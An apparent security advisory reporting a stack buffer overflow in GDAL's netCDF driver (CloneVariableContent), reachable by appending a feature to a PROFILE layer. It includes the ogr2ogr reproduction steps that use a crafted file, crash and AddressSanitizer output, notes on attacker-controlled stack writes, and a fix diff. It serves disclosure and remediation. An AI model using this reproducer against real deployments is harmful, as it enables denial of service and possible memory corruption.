Stack buffer overflow in netCDF driver `CloneVariableContent` via undersized `anDimIds` array

`netCDFDataset::CloneVariableContent` (`frmts/netcdf/netcdfdataset.cpp`) declares a fixed 2-element stack array `int anDimIds[] = {-1, 1}` and passes it to `nc_inq_vardimid()`, which writes one `int` per dimension of the queried variable. When a crafted netCDF file contains a variable with 3 or more dimensions, `nc_inq_vardimid` writes past the end of the 2-int array, producing a stack buffer overflow. The overflow size is `(ndims - 2) * 4` bytes; a 3-dim variable overflows by 4 bytes, a 32-dim variable by 120 bytes. The written values are the variable's dimension IDs, which are attacker-controlled via the crafted file.

The function is reached through the OGR vector append path: appending a feature to a netCDF PROFILE layer that triggers a dimension grow (`GrowDim`) causes the entire file to be rewritten via `CloneGrp`, which calls `CloneVariableContent` for every variable in the group — including any auxiliary variable the attacker placed in the file.

- **Version:** GDAL master `62bcfddda2` (2026-12-09)
- **Vulnerability type:** Stack buffer overflow (CWE-121)
- **File:** `frmts/netcdf/netcdfdataset.cpp`
- **Function:** `netCDFDataset::CloneVariableContent`

### Vulnerable Code

```cpp
// netcdfdataset.cpp:6879-6883
int nVarDimCount = -1;
int status = nc_inq_varndims(old_cdfid, nSrcVarId, &nVarDimCount);
NCDF_ERR(status);
int anDimIds[] = {-1, 1};                                        // 2 ints, 8 bytes
status = nc_inq_vardimid(old_cdfid, nSrcVarId, anDimIds);       // writes nVarDimCount ints
```

`nc_inq_vardimid` writes `nVarDimCount` ints into `anDimIds`. `nVarDimCount` comes from the file header and is unbounded — there is no check reconciling it against the array size of 2. The same file already has the correct pattern: `CloneGrp` (line 7148) uses `int anDimIds[NC_MAX_DIMS]` for the identical query.

The same undersized array also causes an out-of-bounds **read** later in the same function: the loop at line 6935 (`for (int i = 0; i < nVarDimCount; i++)`) reads `anDimIds[i]` at line 6941 for every `i >= 2`. This is not a separate bug — it is a second manifestation of the single defect (the array sized to 2 but used as `nVarDimCount`), and the same one-line fix resolves both the write and the read.

### Root Cause

The buffer is allocated to 2 ints. The `nc_inq_vardimid` call writes `nVarDimCount` ints. No check enforces `nVarDimCount <= 2`, and the already-queried `nVarDimCount` value is not used to size the array.

### PoC

The crafted file `poc_clonevar_stackbof.nc` is a classic netCDF file containing a valid PROFILE vector layer plus a 3-dimensional auxiliary `payload` variable (NC_BYTE, all dims length 1). The overflow is triggered by appending one feature to the layer, which forces `GrowDim`.

**Important:** the profile `GrowDim` only fires on the first append after the file is created. Use a fresh copy of the trigger file for each run.

```bash
cp poc_clonevar_stackbof.nc trigger.nc
printf 'X,Y,name\n20,20,b\n' > append.csv

ogr2ogr -f netCDF -update -append \
  -oo X_POSSIBLE_NAMES=X -oo Y_POSSIBLE_NAMES=Y \
  -nln layer trigger.nc append.csv
```

### Crash on a stock build (no sanitizer)

On an ordinary GDAL build (`-O2 -DNDEBUG`, default stack protector, **unmodified libnetcdf — nothing instrumented**), the 4-byte overflow from a 3-dimensional variable reaches the stack canary and the process aborts. 

```
Abort trap: 6   (SIGABRT, exit code 134)

Crashing backtrace (GDAL 3.14.0dev-62bcfddda2, release build, 2026-12-10):
  __stack_chk_fail
  netCDFDataset::CloneVariableContent(int, int, int, int)   <-- canary smashed here
  netCDFDataset::CloneGrp(int, int, bool, int, int, unsigned long)
  netCDFDataset::GrowDim(int, int, unsigned long)
  netCDFLayer::ICreateFeature(OGRFeature*)
  LayerTranslator::Translate(...)
  GDALVectorTranslate
  main
```

### AddressSanitizer output

GDAL and libnetcdf were both rebuilt with ASan — the faulting instruction executes inside libnetcdf's `nc_inq_vardimid` (netcdf-c 4.9.3, classic-only). 

```
==40594==ERROR: AddressSanitizer: stack-buffer-overflow
WRITE of size 4 thread T0
    #0 NC3_inq_var var.c:712
    #1 NC3_inq_var_all nc3dispatch.c:200
    #2 nc_inq_var dvarinq.c:131
    #3 nc_inq_vardimid dvarinq.c:227
    #4 netCDFDataset::CloneVariableContent(int, int, int, int) netcdfdataset.cpp:6883
    #5 netCDFDataset::CloneGrp(int, int, bool, int, int, unsigned long) netcdfdataset.cpp:7239
    #6 netCDFDataset::GrowDim(int, int, unsigned long) netcdfdataset.cpp:7292
    #7 netCDFLayer::ICreateFeature(OGRFeature*) netcdflayer.cpp:1434
    #8 LayerTranslator::Translate(...) ogr2ogr_lib.cpp:7339
    #9 GDALVectorTranslate ogr2ogr_lib.cpp:3751
    #10 main ogr2ogr_bin.cpp:206

Address is located in stack of thread T0 at offset 56 in frame
    #0 netCDFDataset::CloneVariableContent(int, int, int, int) netcdfdataset.cpp:6878

  This frame has 6 object(s):
    [32, 36) 'nVarDimCount' (line 6879)
    [48, 56) 'anDimIds' (line 6882) <== Memory access at offset 56 overflows this variable
    [80, 84) 'nc_datatype' (line 6885)
    [96, 8288) 'anStart' (line 6932)
    [8544, 16736) 'anCount' (line 6933)
    [16992, 17000) 'nRecords' (line 6934)

SUMMARY: AddressSanitizer: stack-buffer-overflow var.c:712 in NC3_inq_var
```

### Impact

- **Immediate:** Stack buffer overflow leading to DoS (`__stack_chk_fail` abort on hardened builds).
- **Potential:** Attacker-controlled stack write — the overflow content is the variable's dimension IDs from the crafted file. A variable with many dimensions (up to 1024 in NC4, 32 in classic) can overwrite significant portions of the stack frame.
- **Scope:** Any application using GDAL's OGR API to append features to netCDF PROFILE/TIMESERIES layers when the file contains a variable with 3+ dimensions.

### Remediation

Size `anDimIds` from the already-queried `nVarDimCount`, mirroring the existing pattern in `CloneGrp`:

```diff
     int nVarDimCount = -1;
     int status = nc_inq_varndims(old_cdfid, nSrcVarId, &nVarDimCount);
     NCDF_ERR(status);
-    int anDimIds[] = {-1, 1};
-    status = nc_inq_vardimid(old_cdfid, nSrcVarId, anDimIds);
+    if (nVarDimCount < 0 || nVarDimCount > NC_MAX_VAR_DIMS)
+        return false;
+    std::vector<int> anDimIds(nVarDimCount);
+    status = nc_inq_vardimid(old_cdfid, nSrcVarId, anDimIds.data());
```

### Credit

Found by multi-agent vulnerability research pipeline, then hand-triaged and confirmed with the reproducer above.
